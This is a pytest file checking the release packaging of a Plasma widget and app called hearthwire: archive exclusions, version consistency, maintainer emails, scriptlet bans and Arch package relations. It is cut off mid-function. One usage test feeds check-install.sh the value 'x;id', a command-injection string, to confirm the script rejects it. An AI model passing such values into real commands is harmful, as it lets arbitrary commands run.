"""Release packages (packaging/, .github/workflows/release.yml, .gitattributes).

- The source archive the packages are built from (``git archive`` of the tag)
  leaves out tests/, CI, local Claude Code notes and the lab, build output and
  anything git-ignored. Checked with read-only git commands: ``git archive``
  of HEAD with this tree's attributes, and ``git check-attr`` for every file
  a commit of this tree would hold (so new, not yet committed files count).
- pyproject.toml, the helper, metadata.json, the PKGBUILD, the RPM spec, the
  Debian changelog and the README's download names agree on one version.
- No packaging file names an email other than the GitHub no-reply address.
- Packages run no scriptlet of their own and never name a home folder.
- Arch (task 027, one package per computer): packaging/arch/PKGBUILD builds
  one hearthwire package, the Plasma widget with the helper inside (it takes
  the place of 1.2's hearthwire-helper package);
  packaging/arch-hyprland/PKGBUILD builds hearthwire-hyprland from the same
  source tarball, needs no Plasma package and configures exactly the
  reviewed CMake options. packaging/check-install-app.sh checks an
  installed app (paths, modes, owner, ELF hardening).
- Every workflow pins every action to a commit. The release workflow grants
  contents: write to the release job only, which makes a draft release.
- Release workflow (task 017 C): arch-build keeps exactly its package by
  name; hyprland-build/hyprland-test build and install-test the app in their
  own pinned containers; the release gets exactly the planned assets (the
  Arch widget package, the app package, rpm, deb, the source tarball, both
  PKGBUILDs from it), all in SHA256SUMS and the attestation.
- Task 025: hearthwire-hyprland is one prebuilt package with the helper
  inside. Task 027: it carries the widget's files too (provides
  hearthwire-helper of its VERSION-RELEASE, conflicts with hearthwire and
  hearthwire-helper, replaces hearthwire-helper; never provides hearthwire,
  see diagnose-coinstall); hyprland-test installs it alone, hyprland-widget-test
  proves it is the Plasma widget (and that pacman refuses the widget package
  next to it), migration-test moves the published 1.2.2 files (sha256-pinned)
  to the new packages with pacman's pinned --ask=4 answer.
"""

import email.utils
import hashlib
import io
import json
import os
import re
import shlex
import shutil
import struct
import subprocess
import sys
import tarfile
import textwrap
import tomllib
from datetime import datetime
from pathlib import Path

import pytest

import hearthwire
from pkgbuild_reader import ReadError, package_field, read as read_pkgbuild


ROOT = Path(__file__).resolve().parent.parent
PACKAGING = ROOT / "packaging"
PKGBUILD = PACKAGING / "arch" / "PKGBUILD"
APP_PKGBUILD = PACKAGING / "arch-hyprland" / "PKGBUILD"
PKGBUILDS = (PKGBUILD, APP_PKGBUILD)
SPEC = PACKAGING / "fedora" / "hearthwire.spec"
DEBIAN = PACKAGING / "debian"
WORKFLOW = ROOT / ".github" / "workflows" / "release.yml"
GITATTRIBUTES = ROOT / ".gitattributes"
GITIGNORE = ROOT / ".gitignore"
README = ROOT / "README.md"
METADATA = ROOT / "plasmoid" / "metadata.json"

PLUGIN = "io.github.flybytechprog.hearthwire"
MAINTAINER = "flybytech-prog <104578369+flybytech-prog@users.noreply.github.com>"
ALLOWED_EMAIL = "104578369+flybytech-prog@users.noreply.github.com"
EMAIL = re.compile(r"[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Za-z]{2,}")
INSTALLED_ASSETS = (
    "hearthwire.svg", "hearthwire-settings-general.svg", "hearthwire-settings-ai.svg",
    "hearthwire-settings-chat.svg", "hearthwire.notifyrc",
)

# Top-level folders and files the archive must never hold.
EXCLUDED_TOP = {"tests", ".github", ".claude", "build", "dist", ".gitattributes", ".gitignore", ".venv",
                ".superpowers", ".idea", ".vscode"}
# A lab script or folder anywhere (the Plasma test lab lives under .claude/).
LAB = re.compile(r"(^|/)lab([-._/]|$)", re.IGNORECASE)
# What a package build needs from the archive.
REQUIRED_MEMBERS = {
    "pyproject.toml", "LICENSE", "README.md", "plasmoid/metadata.json", "plasmoid/contents/ui/main.qml",
    "src/hearthwire/__init__.py", "src/hearthwire/__main__.py", "src/hearthwire/cli.py",
    "assets/hearthwire.svg", "assets/hearthwire.notifyrc",
}
# Paths that need not exist: each must be export-ignored should it ever be committed.
DECOYS = (
    ".claude/work/lab/lab.sh", ".claude/settings.local.json", "build/lib/hearthwire/cli.py",
    "dist/hearthwire-1.0.0-py3-none-any.whl", "src/hearthwire/__pycache__/cli.cpython-314.pyc",
    "src/hearthwire.egg-info/PKG-INFO", "secrets/token.json", "notes.local", ".venv/bin/python",
    "tests/conftest.py", ".github/workflows/release.yml", "plasmoid/contents/ui/main.qmlc",
    "fixtures/live/claude.json", ".superpowers/session.md",
)


# --- git helpers (read-only) ---------------------------------------------------------------------


def _git(*args, stdin=None):
    if shutil.which("git") is None or not (ROOT / ".git").exists():
        pytest.skip("not a git checkout")
    completed = subprocess.run(
        ["git", "-C", str(ROOT), *args], input=stdin, capture_output=True, timeout=120, check=False,
    )
    if completed.returncode != 0:
        pytest.skip(f"git {args[0]} is not usable here")
    return completed.stdout


def _archive_members():
    """Member names of ``git archive HEAD`` with this tree's .gitattributes."""
    data = _git("archive", "--worktree-attributes", "--format=tar", "HEAD")
    with tarfile.open(fileobj=io.BytesIO(data)) as archive:
        return {member.name.rstrip("/") for member in archive.getmembers()}


def _export_ignored(paths):
    """The paths ``git archive`` leaves out: the path itself or a parent folder is export-ignore."""
    paths = list(paths)
    prefixes = sorted({"/".join(path.split("/")[:depth]) for path in paths
                       for depth in range(1, path.count("/") + 2)})
    output = _git("check-attr", "-z", "--stdin", "export-ignore", stdin=b"\0".join(p.encode() for p in prefixes))
    fields = output.split(b"\0")
    ignored = {fields[i].decode() for i in range(0, len(fields) - 2, 3) if fields[i + 2] == b"set"}
    return {path for path in paths
            if any("/".join(path.split("/")[:depth]) in ignored for depth in range(1, path.count("/") + 2))}


def _git_ignored(paths):
    """The paths .gitignore (and .git/info/exclude) ignore, whether tracked or not."""
    paths = list(paths)
    if not paths:
        return set()
    completed = subprocess.run(
        ["git", "-C", str(ROOT), "check-ignore", "--no-index", "-z", "--stdin"],
        input=b"\0".join(p.encode() for p in paths), capture_output=True, timeout=120, check=False,
    )
    if completed.returncode not in (0, 1):
        pytest.skip("git check-ignore is not usable here")
    return {name.decode() for name in completed.stdout.split(b"\0") if name}


def _would_be_committed():
    """Tracked files plus new files git does not ignore: what a commit of this tree holds."""
    return {name.decode() for name in _git("ls-files", "-z", "-c", "-o", "--exclude-standard").split(b"\0") if name}


def archive_problems(members):
    """Problems with a list of archive member names; an empty list means it is clean."""
    problems = []
    for name in sorted(members):
        top = name.split("/", 1)[0]
        if top in EXCLUDED_TOP:
            problems.append(f"{name}: excluded folder or file")
        elif LAB.search(name):
            problems.append(f"{name}: lab file")
    return problems


# --- the source archive --------------------------------------------------------------------------


def test_the_archive_of_head_leaves_out_tests_ci_notes_and_ignored_files():
    members = _archive_members()
    assert archive_problems(members) == []
    assert _git_ignored(members) == set()
    assert REQUIRED_MEMBERS <= members


def test_a_commit_of_this_tree_would_archive_the_packaging_but_not_the_tests():
    candidates = _would_be_committed()
    kept = candidates - _export_ignored(candidates)
    assert archive_problems(kept) == []
    assert _git_ignored(kept) == set()
    assert REQUIRED_MEMBERS <= kept
    assert {"packaging/arch/PKGBUILD", "packaging/arch-hyprland/PKGBUILD", "packaging/fedora/hearthwire.spec",
            "packaging/debian/control", "packaging/debian/rules", "packaging/check-install.sh",
            "packaging/check-install-app.sh", "packaging/source-archive.sh", "packaging/check-version.py",
            "packaging/RELEASE_NOTES-1.0.0.md"} <= kept
    # Everything under tests/ and .github/ is left out, this file included.
    assert "tests/test_packaging.py" in candidates and "tests/test_packaging.py" not in kept
    assert not {name for name in kept if name.startswith((".github/", "tests/"))}


def test_decoys_would_be_left_out_should_they_ever_be_committed():
    assert _export_ignored(DECOYS) == set(DECOYS)


def _gitignore_patterns():
    lines = GITIGNORE.read_text(encoding="utf-8").splitlines()
    return [line.strip() for line in lines if line.strip() and not line.lstrip().startswith(("#", "!"))]


def test_every_gitignore_pattern_is_export_ignored_too():
    attributes = {line.split()[0] for line in GITATTRIBUTES.read_text(encoding="utf-8").splitlines()
                  if line.strip() and not line.startswith("#") and line.split()[1:] == ["export-ignore"]}
    missing = [pattern for pattern in _gitignore_patterns() if pattern.rstrip("/") not in attributes]
    assert missing == [], "add these .gitignore patterns to .gitattributes as export-ignore: " + ", ".join(missing)


def test_a_sample_of_every_gitignore_pattern_is_left_out():
    samples = []
    for pattern in _gitignore_patterns():
        sample = pattern.rstrip("/").replace("[cod]", "c").replace("*", "sample")
        samples.append(sample + "/file" if pattern.endswith("/") else sample)
    assert _git_ignored(samples) == set(samples)
    assert _export_ignored(samples) == set(samples)


def test_proof_archive_problems_catch_excluded_names():
    members = {"README.md", "tests/conftest.py", ".claude/work/lab/lab.sh", "build/lib/x.py",
               "scripts/lab-init", "docs/lab/notes.md", ".gitattributes", "src/hearthwire/labels.py"}
    assert archive_problems(members) == [
        ".claude/work/lab/lab.sh: excluded folder or file", ".gitattributes: excluded folder or file",
        "build/lib/x.py: excluded folder or file", "docs/lab/notes.md: lab file", "scripts/lab-init: lab file",
        "tests/conftest.py: excluded folder or file",
    ]


# --- one version -----------------------------------------------------------------------------------


def _assignment(text, name):
    found = re.findall(rf"(?m)^{name}=(\S+)$", text)
    assert len(found) == 1, f"{name}= appears {len(found)} times"
    return found[0].strip("'\"")


def _spec_field(text, name):
    found = re.findall(rf"(?m)^{name}:\s*(\S+)", text)
    assert len(found) == 1, f"{name}: appears {len(found)} times"
    return found[0]


def recipe_versions(pkgbuild, spec, changelog, metadata):
    """{source: (version, release)} as each recipe states it."""
    debian = re.match(r"hearthwire \((?P<version>[^-)]+)-(?P<release>[^)]+)\) ", changelog)
    assert debian, "debian/changelog does not start with 'hearthwire (VERSION-RELEASE) '"
    return {
        "PKGBUILD": (_assignment(pkgbuild, "pkgver"), _assignment(pkgbuild, "pkgrel")),
        "spec": (_spec_field(spec, "Version"), _spec_field(spec, "Release").replace("%{?dist}", "")),
        "debian/changelog": (debian["version"], debian["release"]),
        "metadata.json": (json.loads(metadata)["KPlugin"]["Version"], None),
    }


def version_problems(version, versions):
    problems = [f"{source} says {stated}, pyproject.toml {version}"
                for source, (stated, _) in versions.items() if stated != version]
    releases = {release for _, release in versions.values() if release is not None}
    if len(releases) != 1:
        problems.append(f"package releases differ: {sorted(releases)}")
    return problems


def _pyproject_version():
    with (ROOT / "pyproject.toml").open("rb") as handle:
        return tomllib.load(handle)["project"]["version"]


def _texts():
    return (PKGBUILD.read_text(encoding="utf-8"), SPEC.read_text(encoding="utf-8"),
            (DEBIAN / "changelog").read_text(encoding="utf-8"), METADATA.read_text(encoding="utf-8"))


def test_every_recipe_has_the_pyproject_version():
    version = _pyproject_version()
    assert hearthwire.__version__ == version
    assert version_problems(version, recipe_versions(*_texts())) == []
    assert (PACKAGING / f"RELEASE_NOTES-{version}.md").is_file()


def test_proof_a_version_mismatch_is_caught():
    # Mutated in memory only; the real files are never written.
    pkgbuild, spec, changelog, metadata = _texts()
    version = _pyproject_version()
    stale = re.sub(r"(?m)^Version:(\s*)\S+", r"Version:\g<1>0.9.0", spec)
    assert version_problems(version, recipe_versions(pkgbuild, stale, changelog, metadata)) == [
        f"spec says 0.9.0, pyproject.toml {version}"]
    data = json.loads(metadata)
    data["KPlugin"]["Version"] = "2.0.0"
    assert len(version_problems(version, recipe_versions(pkgbuild, spec, changelog, json.dumps(data)))) == 1
    bumped = re.sub(r"(?m)^pkgrel=\S+", "pkgrel=2", pkgbuild)
    assert version_problems(version, recipe_versions(bumped, spec, changelog, metadata)) == [
        "package releases differ: ['1', '2']"]


def changelog_problems(debian, spec, version):
    """Order, width and top version of the Debian changelog and the RPM %changelog."""
    problems = []
    versions = re.findall(r"(?m)^hearthwire \(([^)]+)\) ", debian)
    dates = re.findall(r"(?m)^ -- .*>  (.+)$", debian)
    entries = list(zip(versions, dates))
    stamps = [email.utils.parsedate_to_datetime(date) for _, date in entries]
    if not entries or entries[0][0].split("-")[0] != version:
        problems.append(f"debian top entry is not {version}")
    problems += [f"debian entry {entries[i + 1][0]} is not older than {entries[i][0]}"
                 for i in range(len(stamps) - 1) if not stamps[i] > stamps[i + 1]]
    problems += [f"debian line {n} is over 80 columns" for n, line in enumerate(debian.splitlines(), 1)
                 if len(line) > 80 and not line.startswith(" -- ")]
    log = spec.split("%changelog", 1)[1].strip().splitlines()
    heads = [line for line in log if line.startswith("* ")]
    days = [datetime.strptime(" ".join(h.split()[1:5]), "%a %b %d %Y") for h in heads]
    if not heads or not heads[0].endswith(f" - {version}-1"):
        problems.append(f"spec top entry is not {version}")
    problems += [f"spec entry {i + 1} is older than entry {i + 2}"
                 for i in range(len(days) - 1) if days[i] < days[i + 1]]
    problems += [f"spec line {n} is over 80 columns" for n, line in enumerate(log, 1)
                 if len(line) > 80 and not line.startswith("* ")]
    return problems


def test_the_changelogs_are_ordered_narrow_and_start_at_the_project_version():
    _, spec, changelog, _ = _texts()
    assert changelog_problems(changelog, spec, _pyproject_version()) == []


# The proof's own changelogs (ledger: never the real entries, which move with every release).
SIGNER = "flybytech-prog <104578369+flybytech-prog@users.noreply.github.com>"
PROOF_DEBIAN = (f"hearthwire (2.0.1-1) resolute; urgency=medium\n\n  * Fixes.\n\n"
                f" -- {SIGNER}  Tue, 02 Mar 2027 18:00:00 +0000\n\n"
                f"hearthwire (2.0.0-1) resolute; urgency=medium\n\n  * Same changes as before.\n\n"
                f" -- {SIGNER}  Mon, 01 Mar 2027 12:00:00 +0000\n")
PROOF_SPEC = (f"Name: hearthwire\n\n%changelog\n* Tue Mar 02 2027 {SIGNER} - 2.0.1-1\n- Fixes\n\n"
              f"* Mon Mar 01 2027 {SIGNER} - 2.0.0-1\n- Same changes as before\n")


def test_proof_a_flat_date_a_wide_line_or_a_stale_top_is_caught():
    assert changelog_problems(PROOF_DEBIAN, PROOF_SPEC, "2.0.1") == []
    flat = PROOF_DEBIAN.replace("Tue, 02 Mar 2027 18:00:00", "Mon, 01 Mar 2027 12:00:00")
    assert "debian entry 2.0.0-1 is not older than 2.0.1-1" in changelog_problems(flat, PROOF_SPEC, "2.0.1")
    wide = PROOF_DEBIAN.replace("  * Same changes", "  * " + "x" * 80 + " Same changes", 1)
    assert any("over 80" in p for p in changelog_problems(wide, PROOF_SPEC, "2.0.1"))
    assert changelog_problems(PROOF_DEBIAN, PROOF_SPEC, "9.9.9") == [
        "debian top entry is not 9.9.9", "spec top entry is not 9.9.9"]
    swapped = PROOF_SPEC.replace("Tue Mar 02 2027", "Sun Feb 28 2027", 1)
    assert "spec entry 1 is older than entry 2" in changelog_problems(PROOF_DEBIAN, swapped, "2.0.1")


def test_the_download_names_in_the_readme_and_notes_match_the_packages():
    version = _pyproject_version()
    release = recipe_versions(*_texts())["PKGBUILD"][1]
    fedora = [_image_tag(_workflow_jobs()["fedora-build"]).split(":")[1]]
    names = (f"hearthwire-{version}-{release}-any.pkg.tar.zst",
             f"hearthwire-{version}-{release}.fc{fedora[0]}.noarch.rpm",
             f"hearthwire_{version}-{release}_all.deb",
             f"hearthwire-hyprland-{version}-{release}-x86_64.pkg.tar.zst")
    notes = (PACKAGING / f"RELEASE_NOTES-{version}.md").read_text(encoding="utf-8")
    readme = README.read_text(encoding="utf-8")
    for name in names:
        assert name in readme
        assert name in notes
    for text in (readme, notes):
        listed = set(re.findall(r"hearthwire(?:-helper|-hyprland)?[-_][0-9][\w.+~-]*\.(?:pkg\.tar\.zst|rpm|deb)", text))
        # The published 1.2.2 files the one-time move starts from (plan 027 section 1) may be named too.
        listed -= set(PUBLISHED_122)
        assert listed <= set(names), f"stale package names: {sorted(listed - set(names))}"
    # 1.2's separate helper package is gone: no install line names this release's helper file.
    for text in (readme, notes):
        assert f"hearthwire-helper-{version}" not in text
    # The other release files (the plan's asset list): the notes name all of them, the README
    # the ones its install and build-from-source steps use.
    tarball = f"hearthwire-{version}.tar.gz"
    for name in (tarball, "PKGBUILD-hearthwire", "PKGBUILD-hearthwire-hyprland", "SHA256SUMS"):
        assert name in notes, name
    for name in (tarball, "PKGBUILD-hearthwire-hyprland", "SHA256SUMS"):
        assert name in readme, name
    for text in (readme, notes):
        assert set(re.findall(r"hearthwire-[0-9][\w.+~-]*\.tar\.gz", text)) <= {tarball}


def test_the_release_notes_state_the_python_ties():
    notes = (PACKAGING / f"RELEASE_NOTES-{_pyproject_version()}.md").read_text(encoding="utf-8")
    compatibility = notes.split("## Compatibility\n", 1)[1].split("\n## ", 1)[0]
    flat = re.sub(r"\s+", " ", compatibility)
    assert "- **Fedora**: 43 and 44" in flat
    assert re.search(r"- \*\*Arch[^-]*rebuilt when Arch moves to Python 3\.15", flat)
    assert "- **Ubuntu**: 26.04" in flat
    assert "draft" in notes.lower()


def test_ubuntu_target_is_26_04_lts_everywhere():
    # 26.04 LTS (resolute) is the first Ubuntu LTS with Plasma 6.
    assert re.match(r"hearthwire \([^)]+\) resolute;", (DEBIAN / "changelog").read_text(encoding="utf-8"))
    workflow = WORKFLOW.read_text(encoding="utf-8")
    assert set(re.findall(r"(?m)^\s*container: ubuntu@sha256:[0-9a-f]{64} # ubuntu:(\S+)$", workflow)) == {"26.04"}


# --- emails, maintainers ---------------------------------------------------------------------------


def _packaging_files():
    files = [path for path in PACKAGING.rglob("*") if path.is_file() and "__pycache__" not in path.parts]
    return files + [WORKFLOW, GITATTRIBUTES]


def email_problems(text):
    problems = []
    if "@gmail.com" in text.lower():
        problems.append("a @gmail.com address")
    problems += [f"email {found}" for found in EMAIL.findall(text) if found != ALLOWED_EMAIL]
    return problems


def test_no_packaging_file_names_a_personal_email():
    problems = {str(path.relative_to(ROOT)): email_problems(path.read_text(encoding="utf-8"))
                for path in _packaging_files()}
    assert {path: found for path, found in problems.items() if found} == {}


def test_the_maintainer_is_the_no_reply_identity():
    for path in PKGBUILDS:
        assert path.read_text(encoding="utf-8").startswith(f"# Maintainer: {MAINTAINER}\n"), path
    assert f"\nMaintainer: {MAINTAINER}\n" in (DEBIAN / "control").read_text(encoding="utf-8")
    assert f" -- {MAINTAINER}  " in (DEBIAN / "changelog").read_text(encoding="utf-8")
    assert re.search(rf"(?m)^\* \w{{3}} \w{{3}} [ \d]\d \d{{4}} {re.escape(MAINTAINER)} - ",
                     SPEC.read_text(encoding="utf-8"))
    assert f'PACKAGER="{MAINTAINER}"' in WORKFLOW.read_text(encoding="utf-8")


def test_proof_a_personal_email_is_caught():
    assert email_problems(f"# Maintainer: Someone <someone@GMail.com>\n# {MAINTAINER}") == [
        "a @gmail.com address", "email someone@GMail.com"]
    assert email_problems("Maintainer: me <me@example.org>") == ["email me@example.org"]


# --- what the packages install -------------------------------------------------------------------


def test_every_recipe_installs_the_plasmoid_icons_and_events_system_wide():
    pkgbuild = PKGBUILD.read_text(encoding="utf-8")
    spec = SPEC.read_text(encoding="utf-8")
    install = (DEBIAN / "install").read_text(encoding="utf-8")
    assert "_plugin=" + PLUGIN in pkgbuild and "usr/share/plasma/plasmoids/$_plugin" in pkgbuild
    assert "%global plugin " + PLUGIN in spec and "%{_datadir}/plasma/plasmoids/%{plugin}" in spec
    assert f"usr/share/plasma/plasmoids/{PLUGIN}/" in install
    assert "usr/share/icons/hicolor/scalable/apps" in pkgbuild and "usr/share/knotifications6" in pkgbuild
    for asset in INSTALLED_ASSETS:
        assert f"assets/{asset} usr/share/" in install
        assert asset in spec
        assert asset.rsplit(".", 1)[0] in pkgbuild
    # The helper is the Python package, so `python3 -P -m hearthwire` finds it.
    assert "python -m installer" in pkgbuild
    assert "%pyproject_install" in spec and "%pyproject_save_files -l hearthwire" in spec
    assert "--buildsystem=pybuild" in (DEBIAN / "rules").read_text(encoding="utf-8")


def test_the_packages_need_qt_quick_shapes_and_python_3_11():
    assert "'qt6-declarative'" in PKGBUILD.read_text(encoding="utf-8")
    assert re.search(r"(?m)^Requires:\s+qt6qml\(QtQuick\.Shapes\)$", SPEC.read_text(encoding="utf-8"))
    control = (DEBIAN / "control").read_text(encoding="utf-8")
    assert " qml6-module-qtquick-shapes," in control
    assert " python3 (>= 3.11)," in control
    assert re.search(r"(?m)^Requires:\s+python3 >= 3.11$", SPEC.read_text(encoding="utf-8"))
    with (ROOT / "pyproject.toml").open("rb") as handle:
        assert tomllib.load(handle)["project"]["requires-python"] == ">=3.11"


def test_no_scriptlets_and_no_home_folders():
    spec = SPEC.read_text(encoding="utf-8")
    for path in PKGBUILDS:
        assert pkgbuild_scriptlet_problems(path.read_text(encoding="utf-8")) == [], path
    assert not re.search(r"(?m)^%(pre|post|preun|postun|pretrans|posttrans|triggerin|triggerun|filetriggerin)\b", spec)
    for name in ("preinst", "postinst", "prerm", "postrm", "triggers", "hearthwire.preinst",
                 "hearthwire.postinst", "hearthwire.prerm", "hearthwire.postrm"):
        assert not (DEBIAN / name).exists()
    home = re.compile(r"\$HOME|\$\{HOME\}|~/|/home/|XDG_(CONFIG|DATA|CACHE)_HOME")
    for path in (*PKGBUILDS, SPEC, *[p for p in DEBIAN.rglob("*") if p.is_file()]):
        assert not home.search(path.read_text(encoding="utf-8")), path


HOME = re.compile(r"\$HOME|\$\{HOME\}|~/|/home/|XDG_(CONFIG|DATA|CACHE)_HOME")


def pkgbuild_scriptlet_problems(text):
    """An install scriptlet (top level or in a package function) or a home folder in a PKGBUILD."""
    problems = []
    if re.search(r"(?m)^\s*install=", text):
        problems.append("install= scriptlet")
    if re.search(r"\.install\b", text):
        problems.append("a .install file")
    if HOME.search(text):
        problems.append("names a home folder")
    return problems


def test_proof_a_pkgbuild_scriptlet_or_home_path_is_caught():
    text = APP_PKGBUILD.read_text(encoding="utf-8")
    assert pkgbuild_scriptlet_problems(text.replace("package() {\n", "package() {\n  install=x.install\n")) == [
        "install= scriptlet", "a .install file"]
    assert pkgbuild_scriptlet_problems(text.replace('arch=(', 'install="$pkgname.install"\narch=(')) == [
        "install= scriptlet", "a .install file"]
    widget = PKGBUILD.read_text(encoding="utf-8")
    assert pkgbuild_scriptlet_problems(widget.replace("package() {\n",
                                                      "package() {\n  install -d \"$pkgdir/home/x\"\n")) == [
        "names a home folder"]


def test_the_shell_scripts_parse():
    sh = shutil.which("sh")
    if sh is None:
        pytest.skip("no sh")
    for script in (PACKAGING / "check-install.sh", PACKAGING / "check-install-app.sh", PACKAGING / "source-archive.sh"):
        completed = subprocess.run([sh, "-n", str(script)], capture_output=True, text=True, timeout=30, check=False)
        assert completed.returncode == 0, completed.stderr
        assert script.stat().st_mode & 0o111
    assert (DEBIAN / "rules").stat().st_mode & 0o111
    assert (DEBIAN / "rules").read_text(encoding="utf-8").startswith("#!/usr/bin/make -f\n")


@pytest.mark.parametrize("arguments", [[], ["--helper-only"], ["--widget-only", "1.2.1"], ["1.2.1", "--helper-only"],
                                       ["--helper-only", "1.2.1", "x"], ["--package", "1.2.1"],
                                       ["--package", "hearthwire-hyprland"],
                                       ["--package", "Hearthwire", "1.2.1"],
                                       ["--package", "x;id", "1.2.1"], ["--package", "", "1.2.1"],
                                       ["--package", "--helper-only", "1.2.1"],
                                       ["--helper-only", "--package", "hearthwire-hyprland", "1.2.x"],
                                       # 1.2's option for the separate helper package is gone (task 027).
                                       ["--helper-package", "hearthwire-hyprland", "1.2.1"]])
def test_check_install_usage_errors_exit_2_before_checking_anything(arguments):
    # Only usage: the real checks need an installed package (CI, the lab VM).
    completed = subprocess.run(["sh", str(PACKAGING / "check-install.sh"), *arguments], capture_output=True,
                               text=True, timeout=30, env={"PATH": "/usr/bin:/bin"}, check=False)
    assert completed.returncode == 2
    assert completed.stdout == ""
    assert completed.stderr.startswith("Usage: ")


def test_check_install_knows_the_one_package():
    text = (PACKAGING / "check-install.sh").read_text(encoding="utf-8")
    # Every file belongs to the one package: hearthwire unless --package names the app (plan 027).
    assert "\npackage=hearthwire\n" in text
    assert "helper_package" not in text
    for owned in ('owned_by "$icon" "$package"', 'owned_by /usr/bin/hearthwire "$package"',
                  'owned_by "$location" "$package"', 'owned_by "$plasmoid/metadata.json" "$package"',
                  'owned_by /usr/share/knotifications6/hearthwire.notifyrc "$package"'):
        assert owned in text
    assert len(re.findall(r"owned_by [^\n]* hearthwire(-helper)?$", text, re.MULTILINE)) == 0
    # The 1.2 helper package's name resolves to the one package (pacman -Qq answers a provided name
    # with its provider); the other of the two packages is neither installed nor provided
    # (diagnose-coinstall: the app never provides hearthwire, the widget never hearthwire-hyprland).
    assert 'provider=$(pacman -Qq hearthwire-helper 2>/dev/null || true)' in text
    assert "for name in hearthwire-helper hearthwire; do" not in text
    assert '    hearthwire) other=hearthwire-hyprland ;;\n    *) other=hearthwire ;;\n' in text
    assert 'if found=$(pacman -Qq "$other" 2>/dev/null); then' in text


# --- Arch: the widget PKGBUILD and the app PKGBUILD (task 017, one package per computer since 027) ---

HELPER = "hearthwire-helper"
APP = "hearthwire-hyprland"
HELPER_OPTIONAL = {"gocryptfs", "fuse3", "openssl", "libsecret", "ollama"}
# Plasma-only tools.
WIDGET_OPTIONAL = {"qt6-webengine", "kdialog", "kwallet", "qt6-tools"}
WIDGET_DEPENDS = ["plasma-workspace", "libplasma", "plasma5support", "kirigami", "kcmutils", "knotifications",
                  "qt6-declarative"]
# Plan 027 section 1 (Option A): hearthwire is the widget with the helper inside; the separate
# hearthwire-helper package is gone (1.2.x installs answer y to pacman's "Remove hearthwire-helper?").
# The app's name first: pacman names the first matching conflict in its question and its refusal.
WIDGET_RELATIONS = {"provides": [f"{HELPER}={{version}}-{{release}}"], "conflicts": [APP, HELPER], "replaces": [HELPER]}
WIDGET_MAKEDEPENDS = {"python-build", "python-installer", "python-setuptools", "python-wheel"}
# The app carries the widget's files (inert without Plasma): the widget's Plasma depends are its
# optdepends, qt6-declarative it depends on anyway.
APP_PLASMA_OPTIONAL = set(WIDGET_DEPENDS) - {"qt6-declarative"}
# Never provides hearthwire (see test_the_widget_and_the_app_never_provide_each_others_name).
APP_RELATIONS = {"provides": [f"{HELPER}={{version}}-{{release}}"], "conflicts": ["hearthwire", HELPER],
                 "replaces": [HELPER]}
# Task 025: the helper is inside, so the helper's depends too (python also runs
# find_package(Python3) and app/tools/sync_plasmoid.py in the build).
APP_DEPENDS = {"python", "hicolor-icon-theme", "qt6-base", "qt6-declarative", "qt6-wayland", "qt6-svg",
               "qt6-webengine"}
# Task 025 M1: the prebuilt binary needs the Qt minor it was built with
# (qt_version_tag@Qt_6.N), so the Qt depends start at _qtmin; the helper
# lives in /usr/lib/python<_pymin>/site-packages, so python starts at _pymin.
APP_QT = ("qt6-base", "qt6-declarative", "qt6-wayland", "qt6-svg", "qt6-webengine")
# The helper's wheel: python -m build and python -m installer, as the widget PKGBUILD's.
APP_MAKEDEPENDS = {"cmake", "ninja", "python-build", "python-installer", "python-setuptools", "python-wheel"}
APP_OPTIONAL = {"gocryptfs", "fuse3", "libsecret", "openssl", "ollama", "kdialog", "kwallet",
                "qt6-tools"} | APP_PLASMA_OPTIONAL
APP_LIBSECRET = ("libsecret: unlock the encrypted chat folder with the keyring, and providers that keep their "
                 "sign-in in Secret Service (secret-tool)")
# Plan 017 section 2 (Q4: Release); nothing else, in this order.
APP_CMAKE = ["cmake", "-S", "app", "-B", "build", "-G", "Ninja", "-DCMAKE_BUILD_TYPE=Release",
             "-DCMAKE_INSTALL_PREFIX=/usr", "-DHW_TESTS=OFF", "-DHW_FIXTURES=OFF",
             "-DHW_HELPER_PYTHON=/usr/bin/python3"]
# Never a Plasma, KDE Wallet or bar package for the app outside its optdepends, in any field or
# comment: the app installs and runs without them.
APP_FORBIDDEN = re.compile(r"(?<![\w-])(waybar|plasma-[\w-]*|libplasma|plasma5support|kirigami|kdialog|kwallet\w*|"
                           r"kcmutils|knotifications)(?![\w-])", re.IGNORECASE)
RELATION_FIELDS = ("conflicts", "replaces", "provides")


def _names(entries):
    return {entry.split(":", 1)[0] for entry in entries or []}


def _shared_problems(parsed, version, relations=None):
    """Version, source, license, no install scriptlet, and exactly ``relations`` {field: values} (none by default)."""
    variables = parsed["variables"]
    relations = relations or {}
    problems = []
    if variables.get("pkgver") != version:
        problems.append(f"pkgver {variables.get('pkgver')}, pyproject.toml {version}")
    if variables.get("source") != [f"hearthwire-{version}.tar.gz"]:
        problems.append(f"source {variables.get('source')}")
    if variables.get("license") != ["MIT"]:
        problems.append("license is not MIT")
    for name in parsed["packages"]:
        for field in RELATION_FIELDS + ("install",):
            found = package_field(parsed, name, field)
            if field in relations:
                if found != relations[field]:
                    problems.append(f"{name} {field} {found}, expected {relations[field]}")
            elif found:
                problems.append(f"{name} has {field}")
    return problems


def _bare(depend):
    """A depends entry without its version ("hearthwire-helper=1.2.1-1" -> "hearthwire-helper")."""
    return re.split(r"[<>=]", depend, maxsplit=1)[0]


def _relations(template, version, release):
    return {field: [value.format(version=version, release=release) for value in values]
            for field, values in template.items()}


def widget_problems(text, version):
    """packaging/arch/PKGBUILD: one hearthwire package, the widget with the helper inside (plan 027 section 1)."""
    try:
        parsed = read_pkgbuild(text)
    except ReadError as error:
        return [f"does not parse: {error}"]
    variables, packages = parsed["variables"], parsed["packages"]
    release = variables.get("pkgrel")
    problems = _shared_problems(parsed, version, _relations(WIDGET_RELATIONS, version, release))
    if variables.get("pkgname") != "hearthwire" or list(packages) != ["hearthwire"] or "pkgbase" in variables:
        return problems + [f"pkgname {variables.get('pkgname')}, packages {list(packages)}"]
    if variables.get("arch") != ["any"]:
        problems.append(f"arch {variables.get('arch')}")
    # hicolor-icon-theme: the icons' folder (namcap E without it); python: the helper.
    if variables.get("depends") != ["python", "hicolor-icon-theme"] + WIDGET_DEPENDS:
        problems.append(f"depends {variables.get('depends')}")
    if any(entry.startswith(HELPER) for entry in variables.get("depends") or []):
        problems.append(f"depends on {HELPER}")
    if _names(variables.get("optdepends")) != HELPER_OPTIONAL | WIDGET_OPTIONAL:
        problems.append(f"optdepends {sorted(_names(variables.get('optdepends')))}")
    if set(variables.get("makedepends") or []) != WIDGET_MAKEDEPENDS:
        problems.append(f"makedepends {variables.get('makedepends')}")
    body = "\n".join(parsed["functions"].get("package", []))
    # The helper's files and the widget's, all in the one package.
